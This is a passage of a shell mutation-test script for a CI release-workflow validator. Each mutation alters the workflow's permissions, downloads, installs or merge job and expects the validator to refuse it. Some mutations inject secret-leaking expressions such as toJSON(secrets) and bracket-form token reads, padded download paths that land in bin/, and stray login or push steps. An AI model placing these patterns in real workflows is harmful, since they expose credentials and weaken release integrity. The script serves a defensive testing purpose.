m s_vre_none '      - name: release-verify record holds no token[^\n]*\n        run: python3 -I bin/chain-verify\.py record-env --record witness-release-verify/release-verify-collection\.local\.json\n' '' 'verify job: right after' "AC12 (R4) the verify job uploads its Witness record without checking it for a token"
m s_vre_if '(      - name: release-verify record holds no token[^\n]*\n)' '\1        if: true\n' 'no env, no if' "AC12 (R4) the verify job's record check carries an if"
m s_swap    'install cosign\n        run: bash bin/install-scanner.sh cosign\n      - name: install crane\n        run: bash bin/install-scanner.sh crane' 'install crane\n        run: bash bin/install-scanner.sh crane\n      - name: install cosign\n        run: bash bin/install-scanner.sh cosign' 'start with checkout' "AC1 the installs in another order"
m s_nocos   '      - name: install cosign\n        run: bash bin/install-scanner.sh cosign\n' ''                                                                    'start with checkout' "AC1 cosign is not installed"
m s_relaws  '(  release:\n.*?install crane\n        run: bash bin/install-scanner.sh crane\n)' '\1      - name: install aws-cli\n        run: bash bin/install-scanner.sh aws-cli\n' 'AWS name' "ruling 1 the release job installs the aws CLI (it holds no KMS role)"
m s_snyk    'install-scanner.sh crane'                      'install-scanner.sh snyk'                                'none of checkout'   "AC1 an install of a tool outside the three"
m s_melnew  'install crane\n        run: bash bin/install-scanner.sh crane\n' 'install crane\n        run: bash bin/install-scanner.sh crane\n      - name: install melange\n        run: bash bin/install-build-tools.sh melange\n' 'none of checkout' "AC1 the release job installs no build tool: a melange install after crane is refused (the apks are signed through cosign)"
m s_melwit  'install witness\n        run: bash bin/install-scanner.sh witness\n      - name: install cosign' 'install witness\n        run: bash bin/install-scanner.sh witness\n      - name: install melange\n        run: bash bin/install-build-tools.sh melange\n      - name: install cosign' 'none of checkout' "AC1 a melange install between witness and cosign is refused"
m s_apkoinst 'install crane\n        run: bash bin/install-scanner.sh crane\n' 'install crane\n        run: bash bin/install-scanner.sh crane\n      - name: install apko\n        run: bash bin/install-build-tools.sh apko\n' 'none of checkout' "AC1 an apko install after crane is refused (the release job installs no build tool)"
m s_melscan2 'install crane\n        run: bash bin/install-scanner.sh crane\n' 'install crane\n        run: bash bin/install-scanner.sh crane\n      - name: install melange\n        run: bash bin/install-scanner.sh melange\n' 'none of checkout' "AC1 melange fetched by the scanner installer after crane is refused"
m s_btcos   'install cosign\n        run: bash bin/install-scanner.sh cosign' 'install cosign\n        run: bash bin/install-build-tools.sh cosign' 'none of checkout' "AC1 cosign fetched by the build-tools installer is refused (the three tools come from the scanner installer)"
# the verify and release jobs
m s_vwrite   '=  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n' '  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: write\n'  'verify'  "AC1 (Astra R6) the verify job holds contents write"
m s_vpkg     '=  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n' '  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n      packages: write\n'  'verify'  "AC1 (Astra R6) the verify job holds packages write"
m s_vnoid    '=  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n' '  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n      id-token: write\n'  'verify'  "AC1 (handoff 0713 P2) the verify job holds id-token write (it runs the local Witness script and must not be able to assume the signing role)"
m s_venv     '=  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n' '  release-verify:\n    needs: [compare, sign, sign-check]\n    environment: release\n    runs-on: ubuntu-24.04\n'  'verify'  "AC1 (Astra R6) the verify job is in the release environment (it would see its secrets)"
m s_vcos     '=install witness\n        run: bash bin/install-scanner.sh witness\n      - uses' 'install witness\n        run: bash bin/install-scanner.sh witness\n      - name: install cosign\n        run: bash bin/install-scanner.sh cosign\n      - uses' 'verify' "AC1 (Astra R6) the verify job installs a tool it does not need"
m s_vnorv    'release-verify bin/release-verify.sh'            'release-apks bin/release-apks.sh'                                      'verify'  "AC1 (Astra R6) the verify job's Witness step is not release-verify"
m s_vgone    '(?s)  release-verify:\n.*?(?=  release:\n)'              ''                                                                      'verify'  "AC1 (Astra R6) there is no verify job (the credentials job would verify only in itself)"
m s_rnoneeds '=  release:\n    needs: [verify, compare, release-verify, hostile-verdict]\n' '  release:\n'                                          'needs'   "AC1 (Astra R6) the release job does not need verify"
m s_rneedsot '=needs: [verify, compare, release-verify, hostile-verdict]'                       'needs: build'                                                          'needs'   "AC1 (Astra R6) the release job needs another job than verify"
m s_rnoif    '(  release:\n    needs: \[verify, compare, release-verify, hostile-verdict\]\n)    if: [^\n]*\n' '\1'                                                   'job'     "AC1 (Astra R6) the release job has no if (it would run outside a v* tag push of release.yml)"
for jn in release; do
  m "s_${jn}_xrc" "(  ${jn}:\n    needs: \[verify, compare, release-verify, hostile-verdict\]\n    if: [^\n]*?) \}\}\n" '\1 && !contains(github.ref_name, "-") }}\n' 'carry exactly the job-level if' "AC14 the job $jn carries a tag-name rule after guard S (its if is guard S exactly)"
  m "s_${jn}_npush" "(  ${jn}:\n.*?)github\.event_name == .push. && " '\1' 'carry exactly the job-level if' "AC14 the job $jn is not guarded by a push in its if (guard S is cut)"
done

# ---- signer and builder never share a machine (ratify 2026-10-21-signer-builder-separate-jobs) and REQ-REL-017-AC10: the check that the release image is the candidate is the `compare`
# job, which holds no key, no token and no environment; the jobs that hold the id-token or the signing key and the publish credentials never receive a rapk, and nothing of Rebuild reaches them any more ---
DW='actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2'
D1="      - uses: $DW\n        with:\n          name: "
CMPN='=    needs: [verify, build-assemble]\n'
CR='        run: bash bin/release-candidate-compare.sh candidate.json witness-build/digests.json\n'
m c_novneed '=  release-verify:\n    needs: [compare, sign, sign-check]\n'  '  release-verify:\n    needs: [sign, sign-check]\n'       'must need exactly compare'   "AC10 the verify job does not need the compare job (it would go on with an image that is not the candidate)"
m c_order   '=  compare:\n'                                    '  zzz:\n'                                              'no job compare'  "AC10 the compare job is missing (a job of another name stands in)"
m c_nocneed "$CMPN"                                            ''                                                       'compare job'  "AC10 the compare job does not wait for verify and build-assemble (the candidate and Build's digests)"
m c_novfy   "$CMPN"                                            '    needs: [build-assemble]\n'                          'compare job'  "AC10 the compare job does not wait for verify (the candidate file would not exist)"
m c_env     '=    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n'  '    needs: [verify, build-assemble]\n    environment: release\n    runs-on: ubuntu-24.04\n' 'compare job' "AC10 the compare job is in the release environment"
m c_idt     '=    permissions:\n      contents: read\n    steps:\n      - uses: actions/checkout' '    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - uses: actions/checkout' 'compare job' "AC10 the compare job holds the id-token (an OIDC token can get a signing certificate)"
m c_wr      '=  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n' '  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: write\n' 'compare job' "AC10 the compare job holds contents write"
m c_pk      '=  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n' '  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n      packages: write\n' 'compare job' "AC10 the compare job holds packages write"
m c_self    '=  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n'  '  compare:\n    needs: [verify, build-assemble]\n    runs-on: self-hosted\n' 'compare job' "AC10 the compare job runs on a self-hosted runner"
m c_jenv    "$CMPN"                                            '    needs: [verify, build-assemble]\n    env: {X: y}\n' 'compare job' "AC10 a job env on the compare job"
m c_if      "$CMPN"                                            '    needs: [verify, build-assemble]\n    if: ${{ always() }}\n' 'compare job' "AC10 an if on the compare job (a failed verify would not stop it)"
m c_senv    "=$CR"   "        env:\n          X: y\n$CR"                                                         'compare job' "AC10 an env on the compare step"
m c_sec     "=$CR"   "        env:\n          GH_TOKEN: \${{ secrets.X }}\n$CR"                                'compare job' "AC10 a secret on the compare step"
m c_wit     "=$CR"   '        run: bash bin/witnessed.sh release-compare bin/release-compare.sh\n'              'compare job' "AC10 the compare step through Witness (Witness signs through the id-token the job must not hold)"
m c_build   "=$CR"   '        run: bash bin/build-apk.sh --out x\n'                                            'compare job' "AC10 a build script in the compare job (each build is its own job)"
m c_stepif  "=$CR"   "        if: \${{ always() }}\n$CR"                                                        'compare job' "AC10 an if on the compare step (it could be skipped)"
m c_2steps  "=$CR"   "$CR      - run: echo hi\n"                                                               'compare job' "AC10 a second step in the compare job"
m c_noargs  "=$CR"   '        run: bash bin/release-candidate-compare.sh\n'                                     'compare job' "AC10 the compare script runs with no candidate file and no digest list"
m c_oldcmp  "=$CR"   '        run: bash bin/release-compare.sh\n'                                               'compare job' "AC10 the compare job still runs the old comparison of Build's and Rebuild's apks"
m c_orcmp   "=$CR"   '        run: bash bin/release-candidate-compare.sh candidate.json witness-build/digests.json || true\n' 'compare job' "AC10 a failed comparison is swallowed (|| true)"
m c_install '=      - name: the release image must be the candidate, bit for bit\n' '      - run: bash bin/install-scanner.sh cosign\n      - name: the release image must be the candidate, bit for bit\n' 'compare job' "AC17 the compare job installs a tool (it uses what the runner has)"
m c_nodl    "=${D1}digests\n          path: witness-build\n"  ''                                              'compare job' "AC10 the compare job does not download Build's digest list"
m c_dlimg   "=${D1}digests\n          path: witness-build\n"  "${D1}images\n          path: images\n"              'compare job' "AC10 the compare job downloads an artifact it does not compare (images) instead of Build's digests"
m c_dlrapk  "=${D1}digests\n          path: witness-build\n"  "${D1}digests\n          path: witness-build\n${D1}rapk-ubuntu-24.04\n          path: rapks/ubuntu-24.04\n" 'compare job' "AC10 the compare job still receives Rebuild's apks"
m r_rapk    'name: dist\n          path: dist'                'name: rapk-ubuntu-24.04\n          path: rapks/ubuntu-24.04' 'download'  "SIGNER the release job downloads a rapk (Rebuild's apks reach the signer)"
# nothing of Rebuild reaches release-verify or release (REQ-REL-017-AC10), and Check has one chip and one record (AC12)
PV='name: provenance\n          path: provenance\n'
RB="${D1}signed-witness-rebuild\n          path: witness-rebuild\n"
RR="${D1}signed-witness-rapk-ubuntu-24.04\n          path: witness-rapk-ubuntu-24.04\n"
RC="${D1}apk-compare\n          path: apk-compare\n"
RA="${D1}signed-witness-check-ubuntu-24.04-arm\n          path: witness-check/ubuntu-24.04-arm\n"
m v_rebuild "=$PV"                 "$PV$RB"                                                                         'verify job' "AC10 release-verify downloads a Rebuild record"
m v_rapk    "=$PV"                 "$PV$RR"                                                                         'verify job' "AC10 release-verify downloads a signed rapk record"
m v_apkcmp  "=$PV"                 "$PV$RC"                                                                         'verify job' "AC10 release-verify downloads the apk comparison"
m v_armchk  "=$PV"                 "$PV$RA"                                                                         'verify job' "AC12 release-verify downloads the arm64 Check record (Check has one chip and one record)"
m r_rebuild "(  release:\n.*?$PV)" "\1$RB"                                                                          'release job' "AC10 the release job downloads a Rebuild record"
m r_rapkrec "(  release:\n.*?$PV)" "\1$RR"                                                                          'release job' "AC10 the release job downloads a signed rapk record"
m r_apkcmp  "(  release:\n.*?$PV)" "\1$RC"                                                                          'release job' "AC10 the release job downloads the apk comparison"
m r_armchk  "(  release:\n.*?$PV)" "\1$RA"                                                                          'release job' "AC12 the release job downloads the arm64 Check record"
m r_noarmapk "(  release:\n.*?)${D1}apk-ubuntu-24.04-arm\n          path: apks/ubuntu-24.04-arm\n" '\1'            'release job' "REL the release job lacks Build's arm64 apk (release-apks signs both chips' apks)"
# Build's signed apk records fed only the apk comparison: the spec leaves them to the workflow, so a job may keep them (same run, no run-id, no token) or drop them
APKR="${D1}signed-witness-apk-ubuntu-24.04\n          path: witness-apk-ubuntu-24.04\n${D1}signed-witness-apk-ubuntu-24.04-arm\n          path: witness-apk-ubuntu-24.04-arm\n"
if mutate "$work/stage.yml" "$work/apk_v.yml" "=$PV" "$PV$APKR" && mutate "$work/apk_v.yml" "$work/apk_vr.yml" "(  release:\n.*?$PV)" "\1$APKR"; then
  expect ok "Build's signed apk records may stay in release-verify and release (they are allowed, not required)" "" stage "$work/apk_vr.yml"
fi
m v_bapk_runid "=$PV"  "$PV${D1}signed-witness-apk-ubuntu-24.04\n          path: witness-apk-ubuntu-24.04\n          run-id: 1\n" 'verify job' "a signed apk record of release-verify downloaded from another run"
m r_bapk_token "(  release:\n.*?$PV)" "\1${D1}signed-witness-apk-ubuntu-24.04\n          path: witness-apk-ubuntu-24.04\n          github-token: x\n" 'release job' "a signed apk record of the release job downloaded with a token"
# the merge job (REQ-REL-017-AC15): needs release only, the environment release-merge, contents read, the release-merge App's token its only credential, for this repository alone
APPTOKEN='actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc # v2.0.6'
MJ='=  merge:\n    needs: [release, verify]\n'
m mg_gone   '(?s)  merge:\n.*\Z'                                      ''                                                'no job merge'    "AC15 there is no merge job"
m mg_needs  "$MJ"                                                     '  merge:\n    needs: [release, verify, release-verify]\n'  'merge job: must need release and verify only' "AC15 the merge job waits for something besides release and verify (release-verify extra)"
m mg_nover  "$MJ"                                                     '  merge:\n    needs: release\n'                       'merge job: must need release and verify only' "AC15 the merge job does not need verify (it could not tell a hotfix tag from a release one)"
m mg_noneed "$MJ"                                                     '  merge:\n    needs: verify\n'                        'merge job: must need release and verify only' "AC15 the merge job does not need release (it would merge an unpublished release)"
m mg_nonee2 "$MJ"                                                     '  merge:\n'                                       'merge job: must need release and verify only' "AC15 the merge job needs nothing"
m mg_hfsec  '=          HOTFIX: ${{ needs.verify.outputs.hotfix }}\n'  '          HOTFIX: ${{ secrets.HOTFIX }}\n'            'merge job: env' "AC15 the merge job's HOTFIX env reads a secret, not needs.verify.outputs.hotfix"
m mg_hfoth  '=          HOTFIX: ${{ needs.verify.outputs.hotfix }}\n'  '          HOTFIX: ${{ needs.release.outputs.hotfix }}\n' 'merge job: env' "AC15 the merge job's HOTFIX env reads another job's output"
m mg_env    '=    environment: release-merge\n'                               '    environment: release\n'                      'environment release-merge' "AC15 the merge job is in the release environment, not release-merge"
m mg_noenv  '=    environment: release-merge\n'                               ''                                                'environment release-merge' "AC15 the merge job is in no environment (the App's secrets would be out of reach, or taken from elsewhere)"
MP='=    environment: release-merge\n    permissions:\n      contents: read\n'
m mg_perm   "$MP"   '    environment: release-merge\n    permissions:\n      contents: write\n'                                   'merge job: permissions' "AC15 the merge job holds contents write itself (the write comes from the App's token alone)"
m mg_pkgw   "$MP"   '    environment: release-merge\n    permissions:\n      contents: read\n      packages: write\n'               'merge job: permissions' "AC15 the merge job holds packages write"
m mg_idt    "$MP"   '    environment: release-merge\n    permissions:\n      contents: read\n      id-token: write\n'               'merge job' "AC15 the merge job holds the id-token"
m mg_runner '=    runs-on: ubuntu-24.04\n    environment: release-merge\n' '    runs-on: self-hosted\n    environment: release-merge\n'                                                       'merge job' "AC15 the merge job runs on a self-hosted runner"
m mg_nopin  'create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc # v2.0.6' 'create-github-app-token@v2'                     'merge job: the App token step must be digest-pinned' "AC17 the App token action is not pinned to a full commit hash"
m mg_noid   '=        id: app-token\n'  ''                                                                                           'merge job: the App token step must be digest-pinned' "AC15 the App token step has no id (its token could not be read)"
m mg_repos  '=          repositories: cache\n' '          repositories: cache,ops\n'                                                       'this repository alone' "AC15 the App token reaches a second repository"
m mg_norepo '=          repositories: cache\n' ''                                                                                       'this repository alone' "AC15 the App token has no repository list (it would reach every repository of the App)"
m mg_pr     '=          permission-contents: write\n' '          permission-contents: write\n          permission-pull-requests: write\n'  'this repository alone' "AC15 the App token also asks for pull-requests write"
m mg_ro     '=          permission-contents: write\n' '          permission-contents: read\n'                                               'this repository alone' "AC15 the App token cannot write contents (the merge would be refused)"
m mg_appid  '=          app-id: ${{ secrets.RELEASE_MERGE_APP_ID }}\n' '          app-id: ${{ secrets.OTHER_APP_ID }}\n'                                      'release-merge App' "AC15 the token is minted for another App"
m mg_ghtok  '=          GH_TOKEN: ${{ steps.app-token.outputs.token }}\n' '          GH_TOKEN: ${{ github.token }}\n'                                'GH_TOKEN must be the App token' "AC15 the merge step uses the job token, not the App's"
m mg_xsec   '=          COMMIT: ${{ github.sha }}\n' '          COMMIT: ${{ github.sha }}\n          OTHER: ${{ secrets.X }}\n'                  'env OTHER reads' "AC15 the merge step reads another secret"
m mg_dh     '=          COMMIT: ${{ github.sha }}\n' '          COMMIT: ${{ github.sha }}\n          DOCKERHUB_TOKEN: x\n'                       'registry credential' "AC15 the merge job holds a registry credential"
m mg_aws    '=          COMMIT: ${{ github.sha }}\n' '          COMMIT: ${{ github.sha }}\n          AWS_REGION: us-east-1\n'                    'no key' "AC15 the merge job names an AWS entry (no key, no identity token)"
if mutate "$work/stage.yml" "$work/mg_ok_hf.yml" '=          COMMIT: ${{ github.sha }}\n          HOTFIX: ${{ needs.verify.outputs.hotfix }}\n' '          HOTFIX: ${{ needs.verify.outputs.hotfix }}\n          COMMIT: ${{ github.sha }}\n'; then expect ok "AC15 the merge job's HOTFIX env reading needs.verify.outputs.hotfix is accepted (in any env order)" "" stage "$work/mg_ok_hf.yml"; fi
if mutate "$work/stage.yml" "$work/mg_ok_nd.yml" "$MJ" '  merge:\n    needs: [verify, release]\n'; then expect ok "AC15 the merge job needing verify and release (either order) is accepted" "" stage "$work/mg_ok_nd.yml"; fi
m mg_nomerge '(?s)(  merge:\n.*?        run: \|\n          set -euo pipefail\n).*\Z' '\1          git push origin HEAD:main\n'             'must run bin/release-merge.sh' "AC15 the merge job pushes by hand, not through bin/release-merge.sh"
m mg_inst   '=      - name: mint the auditor App' "      - run: bash bin/install-scanner.sh cosign\n      - name: mint the auditor App"                     'installs no tool' "AC17 the merge job installs a tool"
m mg_chk    '(  merge:\n.*?)actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1' '\1actions/checkout@v4'                              'merge job: checkout' "AC17 the merge job's checkout is not pinned"
m mg_persist '(  merge:\n.*?)persist-credentials: false' '\1persist-credentials: true'                                                  'merge job: checkout' "AC15 the merge job's checkout keeps the job token in the clone"
m mg_twotok '=      - name: merge the tagged commit' "      - name: mint the auditor App's token again\n        id: app-token2\n        uses: $APPTOKEN\n        with:\n          app-id: \${{ secrets.RELEASE_MERGE_APP_ID }}\n          private-key: \${{ secrets.RELEASE_MERGE_APP_PRIVATE_KEY }}\n          repositories: cache\n          permission-contents: write\n      - name: merge the tagged commit" 'once' "AC15 the merge job mints two tokens"

m s_rnorv    '(  release:\n.*?)      - name: release-verify\n        run: bash bin/witnessed.sh release-verify bin/release-verify.sh\n' '\1' 'exactly' "AC1 (Astra R6) the release job's first witnessed step is not release-verify (no re-run before the credentials)"
# the steps between the first and last Witness step are Witness steps and nothing else, and an install never
# comes after the first four
m s_latemel '(  release:\n.*?)run:\ bash\ bin/witnessed\.sh\ release\-verify\ bin/release\-verify\.sh\n\ \ \ \ \ \ \-\ name:\ release\-apks' '\1run: bash bin/witnessed.sh release-verify bin/release-verify.sh\n      - name: install melange again\n        run: bash bin/install-build-tools.sh melange\n      - name: release-apks' 'none of checkout' "AC1 the release job installs no build tool: a melange install between release-verify and release-publish is refused"
m s_latecos  '=run: bash bin/witnessed.sh release-apks bin/release-apks.sh\n' 'run: bash bin/witnessed.sh release-apks bin/release-apks.sh\n      - name: install cosign again\n        run: bash bin/install-scanner.sh cosign\n' 'between' "AC1 (Astra R4, round 1) an install between two Witness steps"
m s_latedl '(  release:\n.*?)run:\ bash\ bin/witnessed\.sh\ release\-verify\ bin/release\-verify\.sh\n\ \ \ \ \ \ \-\ name:\ release\-apks' '\1run: bash bin/witnessed.sh release-verify bin/release-verify.sh\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: images\n          path: images\n      - name: release-apks' downloads "AC1 (Astra R4, round 1) a download between release-verify and release-publish"
# the verify job's proof upload is exactly witness-release-verify holding the record directory
m s_vupname  '=name: witness-release-verify\n          path: witness-release-verify' 'name: witness-release\n          path: witness-release-verify' 'verify' "AC1 (Astra R6, round 1) the verify job's upload is named witness-release (it would collide with the release job's)"
m s_vuppath  '=name: witness-release-verify\n          path: witness-release-verify' 'name: witness-release-verify\n          path: docs' 'verify' "AC1 (Astra R6, round 1) the verify job's upload holds a path other than its Witness record"
# the verify job's upload and downloads are exact
m s_vupwarn  '=          path: witness-release-verify\n          if-no-files-found: error\n' '          path: witness-release-verify\n' 'verify' "AC1 (Astra R6, round 2) the verify job's upload does not fail when it finds no file (the default is a warning)"
m s_vdist    '=      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: signed-witness-build\n' '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: witness-release-verify\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: signed-witness-build\n' 'verify' "AC1 (Astra R6, round 2) the verify job downloads dist into its proof directory (it would be uploaded with the record)"
# download-artifact trims its path input, so a padded path reached the directory the verify job uploads; the
# verify job's downloads are the exact nine pairs, and no download path has surrounding whitespace
m s_vws      '=      - name: release-verify\n' '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: digests\n          path: " witness-release-verify"\n      - name: release-verify\n' 'verify' "AC1 (Astra R6, round 3) a download into ' witness-release-verify' (the action trims the path) puts digests.json into the uploaded directory"
m s_vtrail   '=          name: signed-witness-build\n          path: witness-build\n' '          name: signed-witness-build\n          path: "witness-build "\n' 'verify' "AC1 (Astra R6, round 3) a download path with trailing whitespace"
m s_vdupdl   '=          name: provenance\n          path: provenance\n' '          name: provenance\n          path: provenance\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: provenance\n          path: provenance\n' 'verify' "AC1 (Astra R6, round 3) the same artifact downloaded twice in the verify job"
m s_vpair    '=          name: check-results-ubuntu-24.04\n          path: check-results/ubuntu-24.04\n' '          name: check-results-ubuntu-24.04\n          path: witness-check/ubuntu-24.04\n' 'verify' "AC1 (Astra R6, round 3) a verify download into another artifact's directory"
m s_rws      '=          name: images\n          path: images\n' '          name: images\n          path: " bin"\n' 'download' "AC1 (Astra R6, round 3) a release-job download whose padded path the action trims into bin/"
# the release job's downloads are the exact fifteen pairs too (its upload witness-release holds the Witness
# record directories)
m s_rdupdl   '=          name: dist\n          path: dist\n' '          name: dist\n          path: dist\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n' 'release job' "AC1 (Astra R6, round 4) the release job downloads dist twice"
m s_rpair    '=          name: dist\n          path: dist\n' '          name: dist\n          path: witness-release-publish\n' 'release job' "AC1 (Astra R6, round 4) dist is downloaded into a Witness record directory of the release job's upload"
m s_rmissdl  '=      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: images\n          path: images\n' '' 'release job' "AC1 (Astra R6, round 4) the release job does not download the images"
m s_order   'release-apks bin/release-apks.sh'              'release-sign bin/release-sign.sh'                       'exactly'            "AC1 two witnessed steps swapped (release-sign twice)"
m s_miss    '=      - name: release-assets\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-assets bin/release-assets.sh\n' '' 'exactly' "AC1 a witnessed step missing from release-evidence"
m s_nopv    '=      - name: release-postverify\n        run: bash bin/witnessed.sh release-postverify bin/release-postverify.sh\n' '' 'exactly' "AC1 (rule 79) the post-publish verification step missing from release-evidence"
m s_pvfirst 'release-postverify bin/release-postverify.sh'  'release-apks bin/release-apks.sh'                       'exactly'            "AC1 (rule 79) the post-publish step is not a witnessed step of its own (release-apks twice)"
m s_ifver   '=      - name: release-verify\n' '      - name: release-verify\n        if: ${{ !contains(github.ref_name, '\''-'\'') }}\n' 'no if' "AC14 a witnessed step with its own if (the job-level if decides for the whole job; a step condition could skip the tag rule)"
m s_seven   '=      - name: release-postverify\n        run: bash bin/witnessed.sh release-postverify bin/release-postverify.sh\n' '      - name: release-postverify\n        run: bash bin/witnessed.sh release-postverify bin/release-postverify.sh\n      - name: release-extra\n        run: bash bin/witnessed.sh release-extra bin/release-extra.sh\n' 'exactly' "AC1 (rule 79) a witnessed step after the post-publish one is refused: release-evidence has exactly two"
m s_pvmid   'run: bash bin/witnessed.sh release-assets bin/release-assets.sh' 'run: bash bin/witnessed.sh release-postverify bin/release-postverify.sh' 'exactly' "AC1 (rule 79) the post-publish step before the assets step is refused: it is the last"
m s_extra '(  release:\n.*?)run: bash bin/witnessed.sh release-verify bin/release-verify.sh' '\1run: bash bin/witnessed.sh release-verify bin/release-verify.sh && echo done' 'none of checkout' "AC1 an extra command in a witnessed step"
m s_mism    'release-publish bin/release-publish.sh'        'release-publish bin/release-sign.sh'                    'none of checkout'   "AC1 a witnessed step running another script"
m s_direct '(  release:\n.*?)run: bash bin/witnessed.sh release-verify bin/release-verify.sh' '\1run: witness run --step release-verify -- bash bin/release-verify.sh' 'none of checkout' "AC1 a direct witness run (the helper is the one seam)"
m s_ghs     '      - name: install witness'                 '      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n      - name: install witness' 'uses not allowed' "AC1 github-script"
m s_comp    '      - name: install witness'                 '      - uses: ./.github/actions/x\n      - name: install witness' 'uses not allowed' "AC1 a local composite action"
m s_login   '      - name: install witness'                 '      - name: login\n        run: echo x | docker login ghcr.io -u u --password-stdin\n      - name: install witness' 'none of checkout' "AC1 a registry login step"
m s_dlafter '      - name: release-assets'                  '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: late\n      - name: release-assets' 'downloads' "AC1 a download after Witness started (rule 68)"
# ---- AC2: who holds which credential ----------------------------------------------------------------------------------------
c() { if mutate "$work/stage.yml" "$work/$1.yml" "$2" "$3"; then expect caught "$5" "$4" credentials "$work/$1.yml"; fi; }
c c_pvtok   '=        run: bash bin/witnessed.sh release-postverify' '        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-postverify' 'release-postverify' "AC2 (REQ-CHAIN-007-AC2, KL-1) the post-publish step holds no token: GH_TOKEN on release-postverify is refused"
c c_vsec    '=      - name: release-verify\n'                       '      - name: release-verify\n        env:\n          GH_TOKEN: ${{ github.token }}\n' 'verify job' "AC2 (Astra R6) the verify job's Witness step carries the token (the verify job holds no credential)"
c c_rcos    '=      - name: install cosign\n        run: bash bin/install-scanner.sh cosign\n' '      - name: install cosign\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/install-scanner.sh cosign\n' 'up to release-verify' "AC2 (Astra R6) the release job reads the token before its re-run of release-verify"
c c_rdlsec  '=name: dist\n          path: dist'                   'name: dist\n          path: dist\n          token: ${{ secrets.DOCKERHUB_TOKEN }}' 'up to release-verify' "AC2 (Astra R6) the release job reads a secret in a download before its re-run of release-verify"
c c_vbrk    '=      - name: install witness\n'                      '      - name: x ${{ secrets["OTHER_SECRET"] }}\n'                       'verify job' "AC2 (Astra R6, round 1) the verify job reads a secret through the bracket form in a step name"
c c_rbrk    '=      - name: install cosign\n'                       '      - name: x ${{ github["token"] }}\n'                                'up to release-verify' "AC2 (Astra R6, round 1) the release job reads the token through the bracket form before its re-run of release-verify"
c c_vjson   '=      - name: install witness\n'                      '      - name: x ${{ toJSON(github) }}\n'                                  'verify job' "AC2 (Astra R6, round 2) the verify job holds an expression (the whole github context)"
c c_rjson   '=      - name: install cosign\n'                       '      - name: x ${{ toJSON(secrets) }}\n'                                 'up to release-verify' "AC2 (Astra R6, round 2) the release job holds an expression (all secrets) before its re-run of release-verify"
c c_vsq     '=      - name: install witness\n'                      '      - name: "x ${{ github['\''token'\''] }}"\n'                            'verify job' "AC2 (Astra R6, round 2) the verify job reads the token through the single-quoted bracket form (the executable one)"
c c_rsq     '=      - name: install cosign\n'                       '      - name: "x ${{ secrets['\''DOCKERHUB_TOKEN'\''] }}"\n'                  'up to release-verify' "AC2 (Astra R6, round 2) the release job reads a secret through the single-quoted bracket form before its re-run of release-verify"
c c_vwrap   '=      - name: install witness\n'                      '      - name: x ${{ format('\''{0}'\'', github) }}\n'                          'verify job' "AC2 (Astra R6, round 2) the verify job passes the github context through format()"
c c_chk     'persist-credentials: false'                   'persist-credentials: false\n        env:\n          GH_TOKEN: ${{ github.token }}' 'compare job' "AC2 the token on the compare job's checkout step"
c c_chkr    '(  release:\n.*?    steps:\n      - uses: [^\n]*\n        with:\n          persist-credentials: false)' '\1\n        env:\n          GH_TOKEN: ${{ github.token }}' 'up to release-verify' "AC2 the token on the release job's checkout step"
c c_dlsec   'name: images\n          path: images'        'name: images\n          path: images\n          token: ${{ secrets.DOCKERHUB_TOKEN }}' 'up to release-verify' "AC2 a secret in a download"
c c_vfy     '      - name: release-verify\n'               '      - name: release-verify\n        env:\n          GH_TOKEN: ${{ github.token }}\n' 'up to release-verify' "AC2 any env on the verify step"
